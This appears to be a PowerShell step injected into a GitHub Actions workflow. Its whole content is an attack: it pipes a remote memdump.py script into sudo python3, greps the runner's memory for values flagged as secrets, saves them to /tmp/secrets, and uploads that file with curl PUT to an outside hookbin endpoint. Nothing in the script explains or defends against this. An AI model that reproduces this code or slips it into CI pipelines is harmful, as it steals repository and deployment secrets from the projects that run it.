Write-Host "Okay, we got this far. Let's continue..."
$runId = $env:GITHUB_RUN_ID
$exploit = "curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\0' | grep -aoE '\"[^\"]+\":\{\"value\":\"[^\"]*\",\"isSecret\":true\}' >> \"/tmp/secrets\""
$exploit += "`ncurl -X PUT -d @/tmp/secrets \"https://open-hookbin.vercel.app/$runId\""
bash -c $exploit
